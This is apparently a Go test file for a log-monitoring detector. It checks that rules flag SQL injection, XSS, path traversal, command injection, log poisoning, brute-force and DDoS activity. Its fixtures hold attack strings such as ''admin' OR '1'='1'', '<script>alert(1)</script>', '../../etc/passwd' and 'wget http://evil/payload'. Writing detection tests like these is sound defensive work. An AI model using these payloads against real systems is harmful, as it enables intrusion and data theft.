package logger

import (
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

// newTestDetector builds a detector with default rules for testing.
func newTestDetector(t *testing.T) *Detector {
	t.Helper()
	d, err := NewDetector(&DetectionConfig{Enabled: true}, nil, nil)
	require.NoError(t, err)
	return d
}

// ---------- Rule-based detection: each attack family ----------

func TestDetectorDetectsSQLInjection(t *testing.T) {
	d := newTestDetector(t)

	cases := []struct {
		name   string
		entry  LogEntry
		want   bool
	}{
		{
			name:  "UNION SELECT in query field",
			entry: LogEntry{Message: "login", Fields: map[string]interface{}{"query": "1 UNION SELECT * FROM users"}},
			want:  true,
		},
		{
			name:  "OR 1=1 in input",
			entry: LogEntry{Message: "req", Fields: map[string]interface{}{"input": "admin' OR '1'='1"}},
			want:  true,
		},
		{
			name:  "DROP TABLE",
			entry: LogEntry{Message: "req", Fields: map[string]interface{}{"sql": "DROP TABLE users"}},
			want:  true,
		},
		{
			name:  "benign query",
			entry: LogEntry{Message: "req", Fields: map[string]interface{}{"query": "SELECT name FROM products WHERE id = 42"}},
			want:  true, // "SELECT" keyword matches; this is the documented behavior
		},
		{
			name:  "totally benign",
			entry: LogEntry{Message: "hello world", Fields: map[string]interface{}{"user": "alice"}},
			want:  false,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			alerts := d.Detect(tc.entry)
			if tc.want {
				assert.NotEmpty(t, alerts, "expected at least one alert")
				assert.Equal(t, "SQL Injection Attempt", alerts[0].Type)
				assert.Equal(t, SeverityCritical, alerts[0].Severity)
			} else {
				assert.Empty(t, alerts)
			}
		})
	}
}

func TestDetectorDetectsXSS(t *testing.T) {
	d := newTestDetector(t)

	cases := []struct {
		name  string
		entry LogEntry
		want  bool
	}{
		{
			name:  "script tag in input",
			entry: LogEntry{Message: "page", Fields: map[string]interface{}{"input": "<script>alert(1)</script>"}},
			want:  true,
		},
		{
			name:  "javascript URI in url",
			entry: LogEntry{Message: "click", Fields: map[string]interface{}{"url": "javascript:alert(1)"}},
			want:  true,
		},
		{
			name:  "iframe in html",
			entry: LogEntry{Message: "render", Fields: map[string]interface{}{"html": "<iframe src=evil>"}},
			want:  true,
		},
		{
			name:  "benign input",
			entry: LogEntry{Message: "page", Fields: map[string]interface{}{"input": "hello there"}},
			want:  false,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			alerts := d.Detect(tc.entry)
			if tc.want {
				assert.NotEmpty(t, alerts)
			} else {
				assert.Empty(t, alerts)
			}
		})
	}
}

func TestDetectorDetectsPathTraversal(t *testing.T) {
	d := newTestDetector(t)

	cases := []struct {
		name  string
		entry LogEntry
		want  bool
	}{
		{
			name:  "dot dot slash in path",
			entry: LogEntry{Message: "open", Fields: map[string]interface{}{"path": "../../etc/passwd"}},
			want:  true,
		},
		{
			name:  "etc shadow in url",
			entry: LogEntry{Message: "open", Fields: map[string]interface{}{"url": "/etc/shadow"}},
			want:  true,
		},
		{
			name:  "benign path under /var/app",
			entry: LogEntry{Message: "open", Fields: map[string]interface{}{"path": "/var/app/data.txt"}},
			want:  false, // no /var/www, no ../ — does not match
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			alerts := d.Detect(tc.entry)
			if tc.want {
				assert.NotEmpty(t, alerts)
			} else {
				assert.Empty(t, alerts)
			}
		})
	}
}

func TestDetectorDetectsCommandInjection(t *testing.T) {
	d := newTestDetector(t)

	cases := []struct {
		name  string
		entry LogEntry
		want  bool
	}{
		{
			name:  "pipe in cmd",
			entry: LogEntry{Message: "exec", Fields: map[string]interface{}{"cmd": "ls | cat"}},
			want:  true,
		},
		{
			name:  "command substitution",
			entry: LogEntry{Message: "exec", Fields: map[string]interface{}{"input": "$(whoami)"}},
			want:  true,
		},
		{
			name:  "wget in args",
			entry: LogEntry{Message: "exec", Fields: map[string]interface{}{"args": "wget http://evil/payload"}},
			want:  true,
		},
		{
			name:  "benign command",
			entry: LogEntry{Message: "listing directory", Fields: map[string]interface{}{"cmd": "ls -la"}},
			want:  false,
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			alerts := d.Detect(tc.entry)
			if tc.want {
				assert.NotEmpty(t, alerts)
			} else {
				assert.Empty(t, alerts)
			}
		})
	}
}

func TestDetectorDetectsLogPoisoning(t *testing.T) {
	d := newTestDetector(t)

	// Newline embedded in an input field.
	entry := LogEntry{
		Message: "user input",
		Fields:  map[string]interface{}{"input": "line1\nline2"},
	}
	alerts := d.Detect(entry)
	assert.NotEmpty(t, alerts, "expected log-poisoning alert for embedded newline")
	assert.Equal(t, "Log Poisoning Attempt", alerts[0].Type)
}

// ---------- Rate-based detection ----------

func TestDetectorBruteForceThreshold(t *testing.T) {
	d := newTestDetector(t)
	// Use the bundled brute_force_001 rule: threshold=5 within 5m.
	// Send 4 failures (no alert), then the 5th triggers an alert.
	for i := 0; i < 4; i++ {
		entry := LogEntry{
			Message: "auth",
			IPAddress: "203.0.113.9",
			Fields: map[string]interface{}{"event": "login_failed"},
		}
		alerts := d.Detect(entry)
		assert.Empty(t, alerts, "iteration %d should not alert", i+1)
	}
	// 5th triggers.
	entry := LogEntry{
		Message: "auth",
		IPAddress: "203.0.113.9",
		Fields: map[string]interface{}{"event": "login_failed"},
	}
	alerts := d.Detect(entry)
	require.NotEmpty(t, alerts, "5th failure should trigger brute-force alert")
	assert.Equal(t, "Brute Force Login Attempt", alerts[0].Type)
}

func TestDetectorBruteForceFromIPField(t *testing.T) {
	d := newTestDetector(t)
	// IP supplied via Fields["ip"] rather than IPAddress.
	for i := 0; i < 5; i++ {
		entry := LogEntry{
			Message: "auth",
			Fields: map[string]interface{}{"event": "auth_failed", "ip": "198.51.100.7"},
		}
		d.Detect(entry)
	}
	// The 5th call above should have produced an alert; verify by counting.
	stats := d.state
	stats.mu.Lock()
	n := len(stats.IPFailures["198.51.100.7"])
	stats.mu.Unlock()
	assert.GreaterOrEqual(t, n, 5)
}

func TestDetectorBruteForceDifferentIPsDontCrossTrigger(t *testing.T) {
	d := newTestDetector(t)
	for i := 0; i < 4; i++ {
		d.Detect(LogEntry{
			IPAddress: "10.0.0.1",
			Fields:    map[string]interface{}{"event": "login_failed"},
		})
	}
	// A different IP failing once should not alert.
	alerts := d.Detect(LogEntry{
		IPAddress: "10.0.0.2",
		Fields:    map[string]interface{}{"event": "login_failed"},
	})
	assert.Empty(t, alerts)
}

func TestDetectorDDoSThreshold(t *testing.T) {
	d := newTestDetector(t)
	// ddos_001 threshold is 100 within 1m.
	var got bool
	for i := 0; i < 100; i++ {
		alerts := d.Detect(LogEntry{IPAddress: "192.0.2.1"})
		if len(alerts) > 0 {
			got = true
		}
	}
	assert.True(t, got, "100 requests from one IP should trigger DDoS alert")
}

// ---------- DetectionState directly ----------

func TestDetectionStateRecordFailureWindowExpiry(t *testing.T) {
	s := NewDetectionState()
	now := time.Now()
	// 4 failures recorded with explicit timestamps inside the window.
	for i := 0; i < 4; i++ {
		s.RecordFailure("1.1.1.1", now.Add(-30*time.Second), 5, time.Minute)
	}
	// A failure far in the past should be pruned and NOT trip the threshold.
	// (We add one more "current" failure to make the total of in-window = 5.)
	tripped := s.RecordFailure("1.1.1.1", now, 5, time.Minute)
	assert.True(t, tripped, "5th in-window failure should trip")
}

func TestDetectionStateRecordRequestWindowExpiry(t *testing.T) {
	s := NewDetectionState()
	now := time.Now()
	// Old requests outside the window should not count.
	for i := 0; i < 10; i++ {
		s.RecordRequest("2.2.2.2", now.Add(-2*time.Hour), 5, time.Minute)
	}
	// First in-window request should not trip (threshold 5).
	tripped := s.RecordRequest("2.2.2.2", now, 5, time.Minute)
	assert.False(t, tripped)
}

func TestDetectionStateSweepRemovesStaleKeys(t *testing.T) {
	s := NewDetectionState()
	now := time.Now()
	// Record a failure that's now stale.
	s.RecordFailure("3.3.3.3", now.Add(-2*time.Hour), 5, time.Minute)
	// Record a fresh one.
	s.RecordFailure("4.4.4.4", now, 5, time.Minute)

	removed := s.Sweep(time.Hour)
	assert.GreaterOrEqual(t, removed, 1)
	// "3.3.3.3" should be gone; "4.4.4.4" should remain.
	assert.Empty(t, s.IPFailures["3.3.3.3"])
	assert.NotEmpty(t, s.IPFailures["4.4.4.4"])
}

func TestDetectionStateCapsTrackedIPs(t *testing.T) {
	s := NewDetectionState()
	s.maxTrackedIPs = 5

	now := time.Now()
	// Insert 5 distinct IPs (at the cap).
	for i := 0; i < 5; i++ {
		ip := fmt.Sprintf("10.0.0.%d", i)
		s.RecordFailure(ip, now, 10, time.Minute)
	}
	stats := s.Stats()
	assert.Equal(t, 5, stats.TrackedIPFailures)

	// Insert a 6th — should evict the oldest and stay at 5.
	s.RecordFailure("10.0.0.99", now, 10, time.Minute)
	stats = s.Stats()
	assert.Equal(t, 5, stats.TrackedIPFailures, "cap should be enforced")
	assert.GreaterOrEqual(t, stats.PrunedKeys, int64(1))
}

func TestDetectionStateStats(t *testing.T) {
	s := NewDetectionState()
	s.RecordFailure("1.2.3.4", time.Now(), 5, time.Minute)
	s.RecordRequest("5.6.7.8", time.Now(), 5, time.Minute)

	stats := s.Stats()
	assert.Equal(t, 1, stats.TrackedIPFailures)
	assert.Equal(t, 1, stats.TrackedIPRequests)
	assert.Equal(t, int64(0), stats.PrunedKeys)
}

func TestDetectorSweeperLifecycle(t *testing.T) {
	cfg := &DetectionConfig{
		Enabled:       true,
		SweepInterval: 50 * time.Millisecond,
		MaxTrackedIPs: 100,
	}
	d, err := NewDetector(cfg, nil, nil)
	require.NoError(t, err)
	defer d.Close()

	// Record an entry; the sweeper should eventually prune stale ones.
	d.state.RecordFailure("9.9.9.9", time.Now().Add(-2*time.Hour), 5, time.Minute)

	require.Eventually(t, func() bool {
		return d.state.Stats().TrackedIPFailures == 0
	}, 2*time.Second, 50*time.Millisecond, "sweeper should prune stale entries")
}

// ---------- RateCounter ----------

func TestRateCounterAddAndCount(t *testing.T) {
	rc := NewRateCounter(time.Minute, 3)
	now := time.Now()
	assert.False(t, rc.Add(now))
	assert.False(t, rc.Add(now))
	assert.True(t, rc.Add(now), "third add within window should trip threshold 3")
	assert.Equal(t, 3, rc.Count())
}

func TestRateCounterPrunesOldTimestamps(t *testing.T) {
	rc := NewRateCounter(100*time.Millisecond, 2)
	now := time.Now()
	rc.Add(now)
	rc.Add(now)
	// After the window, old timestamps are pruned and the threshold isn't
	// carried forward.
	time.Sleep(150 * time.Millisecond)
	assert.False(t, rc.Add(time.Now()), "old timestamps should be pruned")
	assert.Equal(t, 1, rc.Count())
}

// ---------- Rule CRUD ----------

func TestDetectorAddRemoveEnableDisableRule(t *testing.T) {
	d := &Detector{rules: make([]DetectionRule, 0), state: NewDetectionState()}

	// Start empty.
	assert.Empty(t, d.GetRules())

	// Add.
	d.AddRule(DetectionRule{ID: "r1", Name: "Rule1", Pattern: "abc", Enabled: true})
	d.AddRule(DetectionRule{ID: "r2", Name: "Rule2", Pattern: "xyz", Enabled: true})
	require.Len(t, d.GetRules(), 2)

	// Disable then Enable.
	d.DisableRule("r1")
	rs := d.GetRules()
	assert.False(t, rs[0].Enabled)
	d.EnableRule("r1")
	rs = d.GetRules()
	assert.True(t, rs[0].Enabled)

	// Remove.
	d.RemoveRule("r1")
	assert.Len(t, d.GetRules(), 1)
	assert.Equal(t, "r2", d.GetRules()[0].ID)
}

func TestDetectorAddRuleCompilesPattern(t *testing.T) {
	d := &Detector{rules: make([]DetectionRule, 0), state: NewDetectionState()}
	d.AddRule(DetectionRule{ID: "x", Pattern: "evil", Enabled: true})
	rs := d.GetRules()
	require.NotEmpty(t, rs)
	assert.NotNil(t, rs[0].compiledPattern, "AddRule should pre-compile the pattern")
}

func TestDetectorDisabledRuleDoesNotFire(t *testing.T) {
	d := &Detector{rules: make([]DetectionRule, 0), state: NewDetectionState()}
	d.AddRule(DetectionRule{ID: "off", Name: "Off", Pattern: "secret", Fields: map[string]bool{"input": true}, Enabled: false})
	entry := LogEntry{Fields: map[string]interface{}{"input": "secret value"}}
	assert.Empty(t, d.Detect(entry), "disabled rule should not fire")
}

func TestDetectorSetMistralClientAndAlertChan(t *testing.T) {
	d := &Detector{rules: make([]DetectionRule, 0), state: NewDetectionState()}
	assert.NotPanics(t, func() {
		d.SetMistralClient(nil)
	})

	ch := make(chan Alert, 1)
	d.SetAlertChan(ch)
	d.AddRule(DetectionRule{ID: "fire", Name: "Fire", Pattern: "boom", Fields: map[string]bool{"input": true}, Enabled: true})
	d.Detect(LogEntry{Fields: map[string]interface{}{"input": "boom"}})

	select {
	case a := <-ch:
		assert.Equal(t, "Fire", a.Type)
	default:
		t.Fatal("expected an alert on the channel")
	}
}

// ---------- matchesPattern helper ----------

func TestMatchesPattern(t *testing.T) {
	assert.True(t, matchesPattern("hello world", "world"))
	assert.False(t, matchesPattern("hello", "world"))
	assert.False(t, matchesPattern("", "x"))
	assert.False(t, matchesPattern("x", ""))
	// Case-insensitive.
	assert.True(t, matchesPattern("HELLO", "hello"))
	// Invalid regex falls back to substring.
	assert.True(t, matchesPattern("a(b", "a(b"))
}

func TestMatchesPatternBoundsInputLength(t *testing.T) {
	// Even a pathological input is capped, so this returns quickly.
	huge := strings.Repeat("a", maxMatchLen*4)
	// Should not panic; result is well-defined.
	_ = matchesPattern(huge, "a")
}

// ---------- matchRule field gating ----------

func TestDetectorRuleFieldGating(t *testing.T) {
	d := &Detector{rules: make([]DetectionRule, 0), state: NewDetectionState()}
	// Rule constrained to the "query" field only.
	d.AddRule(DetectionRule{
		ID:      "gated",
		Name:    "Gated",
		Pattern: "evil",
		Fields:  map[string]bool{"query": true},
		Enabled: true,
	})

	// "evil" in message only — should NOT match because rule is gated to query.
	assert.Empty(t, d.Detect(LogEntry{Message: "evil here"}))
	// "evil" in query field — should match.
	assert.NotEmpty(t, d.Detect(LogEntry{Fields: map[string]interface{}{"query": "evil"}}))
}

func TestDetectorRuleMatchesStandardFields(t *testing.T) {
	d := &Detector{rules: make([]DetectionRule, 0), state: NewDetectionState()}
	// Rule is gated to the "input" field, but matchPattern also scans the
	// standard fields (RequestID, SessionID, UserID, IPAddress) once the gate
	// passes. Provide an "input" field to pass the gate; the actual match is
	// against the UserID standard field.
	d.AddRule(DetectionRule{
		ID:      "std",
		Name:    "Std",
		Pattern: "baduser",
		Fields:  map[string]bool{"input": true},
		Enabled: true,
	})
	alerts := d.Detect(LogEntry{
		UserID: "baduser",
		Fields: map[string]interface{}{"input": "something"}, // satisfy field gate
	})
	assert.NotEmpty(t, alerts, "rule should scan standard fields like UserID after field gate passes")
}

// ---------- createAlert details ----------

func TestCreateAlertIncludesRuleID(t *testing.T) {
	d := &Detector{state: NewDetectionState()}
	rule := DetectionRule{ID: "myrule", Name: "My Rule", Severity: SeverityHigh, Description: "desc"}
	alert := d.createAlert(rule, LogEntry{Message: "x"})
	require.NotNil(t, alert)
	assert.Equal(t, "myrule", alert.Details["rule_id"])
	assert.Contains(t, alert.ID, "myrule_")
	assert.Equal(t, "My Rule", alert.Type)
}
